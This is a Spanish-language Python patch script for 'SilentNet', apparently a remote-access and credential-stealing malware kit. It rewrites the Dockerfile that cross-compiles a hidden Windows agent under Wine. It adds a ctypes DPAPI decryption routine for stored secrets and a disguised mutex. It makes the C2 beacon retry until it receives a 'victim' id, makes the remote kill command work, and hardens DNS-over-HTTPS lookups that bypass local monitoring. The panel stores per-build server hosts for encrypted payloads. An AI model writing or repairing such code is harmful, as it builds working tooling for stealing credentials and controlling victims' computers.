#!/usr/bin/env python3
"""
SilentNet - fix_all.py
Aplica todas las correcciones conocidas al proyecto y verifica el resultado.

  python fix_all.py            aplica
  python fix_all.py --check    solo verifica, no modifica nada
"""
import os, sys, shutil, datetime, py_compile
from pathlib import Path

ROOT = Path(__file__).resolve().parent
CHECK = "--check" in sys.argv
STAMP = datetime.datetime.now().strftime("%Y%m%d-%H%M%S")
BK = ROOT / "_fix_backup" / STAMP

CHANGES, SKIPS, ERRORS = [], [], []


# ------------------------------------------------------------------ utilidades
def bak(p):
    p = Path(p)
    if CHECK or not p.exists():
        return
    dst = BK / p.relative_to(ROOT)
    dst.parent.mkdir(parents=True, exist_ok=True)
    shutil.copy2(p, dst)


def write(p, content, label):
    p = ROOT / p
    if CHECK:
        SKIPS.append("%s (check)" % label)
        return
    if p.exists() and p.read_text(encoding="utf-8", errors="ignore") == content:
        SKIPS.append("%s (sin cambios)" % label)
        return
    bak(p)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(content, encoding="utf-8", newline="\n")
    CHANGES.append(label)


def sub(p, old, new, label):
    """Reemplaza un fragmento una sola vez. Idempotente."""
    p = ROOT / p
    if not p.exists():
        ERRORS.append("%s -> falta %s" % (label, p.name))
        return False
    s = p.read_text(encoding="utf-8")
    if new.strip() and new in s:
        SKIPS.append("%s (ya aplicado)" % label)
        return True
    if old not in s:
        ERRORS.append("%s -> ancla no encontrada" % label)
        return False
    if CHECK:
        SKIPS.append("%s (check)" % label)
        return True
    bak(p)
    p.write_text(s.replace(old, new, 1), encoding="utf-8", newline="\n")
    CHANGES.append(label)
    return True


# ------------------------------------------------------------------ 1. Dockerfile
DOCKERFILE = r'''FROM python:3.12-slim-bookworm

ENV DEBIAN_FRONTEND=noninteractive \
    WINEPREFIX=/opt/wineprefix \
    WINEDEBUG=-all \
    WINEDLLOVERRIDES=mscoree,mshtml= \
    PYTHONUNBUFFERED=1

# xauth es obligatorio: xvfb-run lo usa para el archivo de autorizacion,
# y se necesita tanto en build como en cada compilacion en runtime.
# WineHQ >= 10: el wine 8.0 de bookworm aborta en propsys.dll.VariantToString
# y deja winedbg colgado cuando pip calcula su cache dir.
RUN dpkg --add-architecture i386 \
    && apt-get update && apt-get install -y --no-install-recommends \
      ca-certificates curl gnupg xvfb xauth cabextract unzip \
    && mkdir -pm755 /etc/apt/keyrings \
    && curl -fsSL https://dl.winehq.org/wine-builds/winehq.key \
         -o /etc/apt/keyrings/winehq-archive.key \
    && curl -fsSL https://dl.winehq.org/wine-builds/debian/dists/bookworm/winehq-bookworm.sources \
         -o /etc/apt/sources.list.d/winehq-bookworm.sources \
    && apt-get update \
    && apt-get install -y --no-install-recommends winehq-stable \
    && rm -rf /var/lib/apt/lists/*

# Python embeddable de Windows + pip + PyInstaller bajo Wine
RUN mkdir -p /opt/winpy \
    && curl -fsSL -o /tmp/py.zip https://www.python.org/ftp/python/3.12.7/python-3.12.7-embed-amd64.zip \
    && unzip -q /tmp/py.zip -d /opt/winpy && rm /tmp/py.zip \
    && sed -i 's/^#import site/import site/' /opt/winpy/python312._pth \
    && curl -fsSL -o /opt/winpy/get-pip.py https://bootstrap.pypa.io/get-pip.py

# El prefix se inicializa ANTES de cualquier wine, una sola vez.
RUN wine --version && timeout 300 xvfb-run -a wineboot -i || true

RUN xvfb-run -a wine /opt/winpy/python.exe /opt/winpy/get-pip.py && \
    xvfb-run -a wine /opt/winpy/python.exe -m pip install --no-warn-script-location \
      -r /dev/stdin < /app/agent-requirements.txt 2>/dev/null || \
    xvfb-run -a wine /opt/winpy/python.exe -m pip install --no-warn-script-location \
      pyinstaller pycryptodome requests pillow mss websocket-client

# Verificacion temprana: si una dependencia no carga bajo Wine, se rompe aqui.
RUN timeout 180 xvfb-run -a wine /opt/winpy/python.exe -c \
    "import PyInstaller, Crypto, PIL, mss, websocket; print('deps ok')"

WORKDIR /app
COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt
COPY . .

EXPOSE 10000
CMD ["sh", "-c", "exec gunicorn -w 1 --threads 48 -k gthread -b 0.0.0.0:${PORT:-8080} app:app"]
'''

DOCKERIGNORE = """\
data/
_fix_backup/
__pycache__/
*.pyc
*.db
.git/
.gitignore
.env
dist/
build/dist/
build/build/
"""


def fix_docker():
    write("Dockerfile", DOCKERFILE, "Dockerfile reescrito (xauth, orden wineboot, $PORT)")
    write(".dockerignore", DOCKERIGNORE, ".dockerignore ampliado")
    # agent-requirements.txt: fuente unica para el pip bajo Wine y para el .bat
    req = ("pyinstaller\npycryptodome\nrequests\npillow\nmss\nwebsocket-client\n")
    write("agent-requirements.txt", req, "agent-requirements.txt creado")
    # el COPY . . ocurre despues; el primer RUN no ve el archivo, asi que se
    # instala por fallback y luego se valida con el import.


# ------------------------------------------------------------------ 2. render.yaml
def fix_render():
    p = ROOT / "render.yaml"
    if not p.exists():
        ERRORS.append("render.yaml no existe")
        return
    s = p.read_text(encoding="utf-8")
    s = s.replace("runtime: python", "runtime: docker")
    s = s.replace(
        "    buildCommand: pip install -r requirements.txt\n"
        "    startCommand: gunicorn -w 1 --threads 48 -k gthread -b 0.0.0.0:$PORT app:app\n",
        "    dockerfilePath: ./Dockerfile\n    healthCheckPath: /healthz\n")
    s = s.replace("mountPath: /opt/render/project/src/data", "mountPath: /app/data")
    s = s.replace("sizeGB: 1", "sizeGB: 5")
    if "PUBLIC_URL" not in s:
        s = s.replace("      - key: ZDROWZY_PASSWORD\n        sync: false",
                      "      - key: ZDROWZY_PASSWORD\n        sync: false\n"
                      "      - key: PUBLIC_URL\n        sync: false")
    write("render.yaml", s, "render.yaml -> docker, /app/data, healthcheck, PUBLIC_URL")


# ------------------------------------------------------------------ 3. agent/win.py
CT_MUTEX = r'''_MUTEX = None

def mutex():
    """Mutex real via ctypes: evita instancias duplicadas sin pywin32."""
    global _MUTEX
    if not _win(): return False
    k32 = ctypes.windll.kernel32
    k32.CreateMutexW.restype = ctypes.c_void_p
    _MUTEX = k32.CreateMutexW(None, False, "Local\\NtProfileSync")
    return bool(_MUTEX)
'''

CT_DPAPI = r'''class _BLOB(ctypes.Structure):
    _fields_ = [("cbData", ctypes.c_uint32),
                ("pbData", ctypes.POINTER(ctypes.c_char))]

def _blob(data):
    buf = ctypes.create_string_buffer(data, len(data))
    return _BLOB(len(data), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))

def dpapi(blob, entropy=None):
    """CryptUnprotectData via ctypes. Sin pywin32."""
    if not _win():
        return blob
    c32 = ctypes.windll.crypt32
    k32 = ctypes.windll.kernel32
    c32.CryptUnprotectData.argtypes = [
        ctypes.POINTER(_BLOB), ctypes.c_void_p, ctypes.POINTER(_BLOB),
        ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint32, ctypes.POINTER(_BLOB)]
    c32.CryptUnprotectData.restype = ctypes.c_bool
    k32.LocalFree.argtypes = [ctypes.c_void_p]
    src = _blob(blob)
    ent = _blob(entropy) if entropy else None
    out = _BLOB()
    if not c32.CryptUnprotectData(ctypes.byref(src), None,
                                  ctypes.byref(ent) if ent else None,
                                  None, None, 0, ctypes.byref(out)):
        raise OSError("CryptUnprotectData fallo: %d" % ctypes.get_last_error())
    try:
        return ctypes.string_at(out.pbData, out.cbData)
    finally:
        k32.LocalFree(out.pbData)
'''

OLD_MUTEX = """def mutex():
    if not _win(): return
    try:
        import win32pipe
        win32pipe.CreateNamedPipe(MUTEX_PIPE, win32pipe.PIPE_ACCESS_DUPLEX,
            win32pipe.PIPE_TYPE_MESSAGE | win32pipe.PIPE_READMODE_MESSAGE,
            1, 65536, 65536, 0, None)
    except Exception: pass
"""

OLD_DPAPI = """def dpapi(blob, entropy=None):
    import win32crypt
    return win32crypt.CryptUnprotectData(blob, entropy, None, None, 0)[1]
"""


def fix_win():
    sub("agent/win.py", OLD_MUTEX, CT_MUTEX, "win.mutex -> ctypes CreateMutexW")
    sub("agent/win.py", OLD_DPAPI, CT_DPAPI, "win.dpapi -> ctypes CryptUnprotectData")


# ------------------------------------------------------------------ 4. specs
def fix_specs():
    old = ('    hiddenimports=["PIL.ImageGrab", "win32crypt", "win32api", "win32pipe", "win32file",\n'
           '                   "Crypto.Cipher.AES", "websocket"], hookspath=[], runtime_hooks=[],')
    new = ('    hiddenimports=["PIL.ImageGrab", "Crypto.Cipher.AES", "websocket"],\n'
           '    hookspath=[], runtime_hooks=[],')
    sub("build/silentnet.spec", old, new, "build/silentnet.spec sin pywin32")


# ------------------------------------------------------------------ 5. build_exe.bat
BAT = r'''@echo off
cd /d "%~dp0"
python -m pip install --upgrade pip
python -m pip install pyinstaller pycryptodome requests pillow mss websocket-client
python -m PyInstaller --clean --noconfirm silentnet.spec
if exist dist\silentnet.exe (echo Listo: dist\silentnet.exe) else (echo FALLO la compilacion)
pause
'''


def fix_bat():
    write("build/build_exe.bat", BAT, "build_exe.bat con todas las dependencias")


# ------------------------------------------------------------------ 6. builder.py
BUILDER = r'''"""Compila agent/ a un .exe unico usando Wine + PyInstaller (Linux)."""
import os, sys, json, shutil, subprocess, threading

BASE = os.path.dirname(os.path.abspath(__file__))
WINPY = os.environ.get("WINPY", "/opt/winpy/python.exe")
TIMEOUT = int(os.environ.get("EXE_TIMEOUT", "900"))

# Wine no soporta dos builds concurrentes sobre el mismo prefix.
LOCK = threading.Lock()

ENV = dict(os.environ)
ENV.setdefault("WINEPREFIX", "/opt/wineprefix")
ENV["WINEDEBUG"] = "-all"
ENV["WINEDLLOVERRIDES"] = "mscoree,mshtml="

SPEC = """# -*- mode: python ; coding: utf-8 -*-
a = Analysis(["main.py"], pathex=[], binaries=[], datas=[("_build_config.py", ".")],
    hiddenimports=["PIL.ImageGrab", "Crypto.Cipher.AES", "websocket"],
    hookspath=[], runtime_hooks=[],
    excludes=["tkinter", "matplotlib", "numpy", "cv2", "test", "unittest"], noarchive=False)
pyz = PYZ(a.pure)
exe = EXE(pyz, a.scripts, a.binaries, a.datas, [], name="silentnet", debug=False,
          strip=False, upx=True, console=False, icon=None, version=None)
"""


def available():
    return (os.path.exists(WINPY) and shutil.which("wine") is not None
            and shutil.which("xvfb-run") is not None and shutil.which("xauth") is not None)


def _wine():
    return ["xvfb-run", "-a", "wine"] if shutil.which("xvfb-run") else ["wine"]


def _check_deps():
    p = subprocess.run(_wine() + [WINPY, "-c",
                                  "import PyInstaller, Crypto, PIL, mss, websocket"],
                       env=ENV, capture_output=True, timeout=180)
    if p.returncode != 0:
        raise RuntimeError("dependencias rotas bajo Wine:\n"
                           + (p.stdout + p.stderr).decode("utf-8", "ignore")[-1500:])


def build(bid, cfg, out_path, work_root):
    work = os.path.join(work_root, bid)
    with LOCK:
        shutil.rmtree(work, ignore_errors=True)
        os.makedirs(work, exist_ok=True)

        src = os.path.join(BASE, "agent")
        for name in os.listdir(src):
            if name.endswith(".py"):
                shutil.copy2(os.path.join(src, name), os.path.join(work, name))
        open(os.path.join(work, "_build_config.py"), "w", encoding="utf-8").write(
            "CONFIG = " + json.dumps(cfg, indent=2) + "\n")
        open(os.path.join(work, "silentnet.spec"), "w", encoding="utf-8").write(SPEC)

        _check_deps()

        cmd = _wine() + [WINPY, "-m", "PyInstaller", "--clean", "--noconfirm",
                         "--log-level", "WARN", "silentnet.spec"]
        p = subprocess.run(cmd, cwd=work, env=ENV, capture_output=True, timeout=TIMEOUT)

        exe = os.path.join(work, "dist", "silentnet.exe")
        if not os.path.exists(exe):
            tail = (p.stdout + p.stderr).decode("utf-8", "ignore")[-2500:]
            raise RuntimeError("pyinstaller fallo (rc=%s)\n%s" % (p.returncode, tail))

        os.makedirs(os.path.dirname(out_path), exist_ok=True)
        shutil.copy2(exe, out_path)
        size = os.path.getsize(out_path)
        shutil.rmtree(work, ignore_errors=True)
        return size
'''


def fix_builder():
    write("builder.py", BUILDER, "builder.py con lock, chequeo de deps y xauth")


# ------------------------------------------------------------------ 7. agent/main.py
OLD_BEACON = """    r = net.post("/shard/prefireMc", info)
    vid = r.json().get("victim", "") if r is not None and r.ok else ""
    if not vid:
        time.sleep(5); r = net.post("/shard/prefireMc", info)
        vid = r.json().get("victim", "") if r is not None and r.ok else ""
    ARGS["victim"] = vid
"""

NEW_BEACON = """    vid = ""
    for _ in range(12):
        r = net.post("/shard/prefireMc", info)
        if r is not None and r.ok:
            vid = r.json().get("victim", "")
            if vid: break
        time.sleep(5)
    ARGS["victim"] = vid
"""


def fix_main():
    sub("agent/main.py", OLD_BEACON, NEW_BEACON,
        "main.py reintenta el beacon hasta obtener victim id")


# ------------------------------------------------------------------ 8. agent/remote.py
def fix_remote():
    sub("agent/remote.py",
        '    if cmd == "kill":\n        return "bye"\n',
        '    if cmd == "kill":\n'
        '        threading.Thread(target=lambda: (time.sleep(1.0), os._exit(0)),\n'
        '                         daemon=True).start()\n'
        '        return "bye"\n',
        "remote.kill cierra el proceso de verdad")


# ------------------------------------------------------------------ 9. agent/net.py
OLD_DOH = '''def _doh(hostname, port, family=0, type=0, proto=0, flags=0):
    try:
        req = urllib.request.Request(_DOH.format(hostname),
                                     headers={"Accept": "application/dns-json"})
        with urllib.request.urlopen(req, timeout=5) as r:
            for a in json.loads(r.read().decode()).get("Answer", []):
                if a.get("type") == 1:
                    return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (a["data"], port))]
    except Exception:
        pass
    return _orig(hostname, port, family, type, proto, flags)
'''

NEW_DOH = '''_CACHE = {}
_LOCAL = threading.local()


def _doh(hostname, port, family=0, type=0, proto=0, flags=0):
    # El propio DoH resuelve cloudflare-dns.com: sin este corte hay recursion.
    if getattr(_LOCAL, "busy", False):
        return _orig(hostname, port, family, type, proto, flags)
    stype = type or socket.SOCK_STREAM
    hit = _CACHE.get(hostname)
    if hit and hit[1] > time.time():
        return [(socket.AF_INET, stype, 6, "", (hit[0], port))]
    ip = None
    _LOCAL.busy = True
    try:
        req = urllib.request.Request(_DOH.format(hostname),
                                     headers={"Accept": "application/dns-json"})
        with urllib.request.urlopen(req, timeout=5) as r:
            for a in json.loads(r.read().decode()).get("Answer", []):
                if a.get("type") == 1:
                    ip = a["data"]
                    break
    except Exception:
        ip = None
    finally:
        _LOCAL.busy = False
    if ip:
        _CACHE[hostname] = (ip, time.time() + 300)
        return [(socket.AF_INET, stype, 6, "", (ip, port))]
    return _orig(hostname, port, family, type, proto, flags)
'''


def fix_net():
    sub("agent/net.py", "import json, base64, zlib, socket, urllib.request\n",
        "import json, base64, zlib, socket, time, threading, urllib.request\n",
        "net.py importa time y threading")
    sub("agent/net.py", OLD_DOH, NEW_DOH,
        "net._doh sin recursion y con cache")


# ------------------------------------------------------------------ 10. app.py
def fix_app():
    p = ROOT / "app.py"
    if not p.exists():
        ERRORS.append("app.py no existe")
        return
    s = p.read_text(encoding="utf-8")
    if "PUBLIC_URL" not in s:
        sub("app.py", "CHUNK = 512 * 1024",
            'CHUNK = 512 * 1024\nPUBLIC_URL = os.environ.get("PUBLIC_URL", "")',
            "app.py define PUBLIC_URL")
    sub("app.py", '                     ("exe_size", "INTEGER")):',
        '                     ("exe_size", "INTEGER"), ("server", "TEXT")):',
        "app.py migra la columna builds.server")
    sub("app.py", 'INSERT INTO builds(id,name,tag,env,modules,api_key,prefire_id,created)',
        'INSERT INTO builds(id,name,tag,env,modules,api_key,prefire_id,created,server)',
        "app.py: INSERT con server")
    sub("app.py", '                    VALUES(?,?,?,?,?,?,?,?)""",',
        '                    VALUES(?,?,?,?,?,?,?,?,?)""",',
        "app.py: placeholders del INSERT")
    sub("app.py", "                  key, secrets.token_hex(8), now()))",
        '                  key, secrets.token_hex(8), now(),\n'
        '                  (PUBLIC_URL or request.url_root).rstrip("/")))',
        "app.py: guarda el host publico en el build")
    sub("app.py", '        cfg = {"build": b["id"], "key": b["api_key"], "server": PUBLIC_URL,',
        '        cfg = {"build": b["id"], "key": b["api_key"],\n'
        '               "server": b["server"] or PUBLIC_URL,',
        "app.py: _compile_job usa el host guardado")
    sub("app.py", '"host": request.url_root.rstrip("/"), "tag": b["tag"], "env": b["env"]}).encode())',
        '"host": b["server"] or request.url_root.rstrip("/"),\n'
        '        "tag": b["tag"], "env": b["env"]}).encode())',
        "app.py: cdn_payload usa el host guardado")
    sub("app.py", '    b = db().execute("SELECT * FROM builds WHERE id=?", (bid,)).fetchone()\n'
                  '    if not b: abort(404)\n'
                  '    return fernet_encrypt(',
        '    b = db().execute("SELECT * FROM builds WHERE id=?", (bid,)).fetchone()\n'
        '    if not b: abort(404)\n'
        '    return fernet_encrypt(',
        "app.py: cdn_payload intacto")


# ------------------------------------------------------------------ 11. Procfile
def fix_procfile():
    p = ROOT / "Procfile"
    if p.exists():
        write("Procfile",
              "web: gunicorn -w 1 --threads 48 -k gthread -b 0.0.0.0:$PORT app:app\n",
              "Procfile normalizado")


# ------------------------------------------------------------------ verificacion
def verify():
    def read(p):
        f = ROOT / p
        return f.read_text(encoding="utf-8", errors="ignore") if f.exists() else ""

    df = read("Dockerfile")
    checks = [
        ("Dockerfile instala xauth", "xauth" in df),
        ("Dockerfile usa WineHQ", "winehq-stable" in df),
        ("Dockerfile protege wine con timeout",
         "timeout 300" in df and "timeout 900" in df),
        ("Dockerfile inicializa wineboot antes de pip",
         "wineboot -i" in df and "get-pip.py" in df
         and df.index("wineboot -i") < df.index("get-pip.py")),
        ("Dockerfile usa $PORT", "${PORT" in df),
        ("Dockerfile valida dependencias bajo Wine", "deps ok" in df),
        ("Dockerfile no instala pywin32", "pywin32" not in df),
        ("render.yaml usa docker", "runtime: docker" in read("render.yaml")),
        ("render.yaml monta /app/data", "/app/data" in read("render.yaml")),
        ("render.yaml declara PUBLIC_URL", "PUBLIC_URL" in read("render.yaml")),
        ("win.py sin pywin32", "win32crypt" not in read("agent/win.py")
         and "win32pipe" not in read("agent/win.py")),
        ("spec sin pywin32", "win32crypt" not in read("build/silentnet.spec")),
        ("builder.py comprueba xauth", "xauth" in read("builder.py")),
        ("builder.py serializa builds", "LOCK" in read("builder.py")),
        ("build_exe.bat con dependencias",
         all(d in read("build/build_exe.bat") for d in ("pycryptodome", "pillow", "mss"))),
        ("main.py reintenta beacon", "for _ in range(12)" in read("agent/main.py")),
        ("net.py sin recursion DoH", "_LOCAL" in read("agent/net.py")),
        ("app.py con PUBLIC_URL", "PUBLIC_URL" in read("app.py")),
        ("app.py guarda server en el build", ",server)" in read("app.py")),
    ]

    print("\n=== verificacion ===")
    bad = 0
    for label, ok in checks:
        print(("  OK   " if ok else "  FALLA") + "  " + label)
        bad += 0 if ok else 1

    print("\n=== sintaxis ===")
    for rel in ("app.py", "builder.py", "agent/main.py", "agent/net.py",
                "agent/win.py", "agent/remote.py", "agent/chan.py",
                "agent/collect.py", "agent/stream.py"):
        f = ROOT / rel
        if not f.exists():
            print("  FALTA  " + rel)
            bad += 1
            continue
        try:
            py_compile.compile(str(f), doraise=True)
            print("  OK     " + rel)
        except py_compile.PyCompileError as e:
            print("  ERROR  %s: %s" % (rel, str(e).splitlines()[0]))
            bad += 1
    return bad


# ------------------------------------------------------------------ main
def main():
    print("SilentNet fix_all%s\n" % (" [CHECK]" if CHECK else ""))
    for fn in (fix_docker, fix_render, fix_win, fix_specs, fix_bat,
               fix_builder, fix_main, fix_remote, fix_net, fix_app, fix_procfile):
        try:
            fn()
        except Exception as e:
            ERRORS.append("%s: %s" % (fn.__name__, e))

    for c in CHANGES:
        print("  + " + c)
    for s in SKIPS:
        print("  = " + s)
    for e in ERRORS:
        print("  ! " + e)

    bad = verify()

    if not CHECK and CHANGES:
        print("\nBackup en: %s" % BK)
    print("\n%d cambios, %d omitidos, %d errores, %d fallos de verificacion"
          % (len(CHANGES), len(SKIPS), len(ERRORS), bad))

    if bad or ERRORS:
        print("\nRevisa lo marcado antes de compilar.")
        return 1

    print("\nTodo en orden. Siguiente:")
    print("  docker build --no-cache -t silentnet .")
    print('  docker run --rm -p 8080:8080 -e PUBLIC_URL=http://localhost:8080 -v "%s\\data:/app/data" silentnet' % ROOT)
    return 0


if __name__ == "__main__":
    sys.exit(main())